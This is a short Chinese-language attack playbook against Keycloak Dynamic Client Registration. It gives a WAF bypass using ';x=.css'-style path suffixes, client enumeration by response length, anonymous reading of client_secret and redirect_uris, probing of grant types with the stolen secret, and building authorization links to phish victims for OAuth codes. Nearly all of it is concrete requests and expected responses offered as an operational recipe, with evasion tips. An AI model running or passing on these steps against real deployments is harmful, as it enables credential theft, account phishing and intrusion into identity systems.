## 适用条件
Keycloak（7.x 实测）realm 开启 Dynamic Client Registration；前置 nginx/Azion/Radware 只按静态后缀（.css/.js）放行到后端；目标 client 为 public 类型时，泄漏 secret 不等于权限。

## 步骤
1) 绕 WAF：`GET /auth/realms/{realm}/clients-registrations/openid-connect/{client};x=.css`（也试 `;a.css` / `%3Bx%3D.css`），带 `Cookie: security=true`，用原生 socket+TLS 直连，勿过 mitmproxy。
2) 判据（按 body 长度，勿用全量长度）：
   - 77B `{"error":"invalid_token","error_description":"Failed to authenticate client"}` = client 存在且机密型
   - 126B `Not authorized to view client. Not valid token or client credentials provided.` = 不存在
   - 200 = 匿名读出完整注册信息（client_secret / redirect_uris / registration_client_uri）
3) 拿到 secret 后先看注册信息判定上限：`subject_type=public` + `grant_types=["authorization_code","refresh_token"]` ⇒
   - client_credentials → 401 `Public client not allowed to retrieve service account`
   - password → 400 `Client not allowed for direct access grants`
   - authorization_code + 伪 code → 400 `Code not valid`（证明 secret 有效但无 code）
4) PUT/DELETE 带 Basic secret → 401 `Not authorized to update client`，写侧不可接管。
5) 残余面：授权端点带合法 redirect_uri 渲染登录页（200），`prompt=none` 无会话 302 `?error=login_required` 可无损校验 redirect_uri 是否注册；构造授权链接做钓鱼抓 code（需受害者人机）。
6) logout `?redirect_uri=` 通常 400 严格校验，无开放重定向。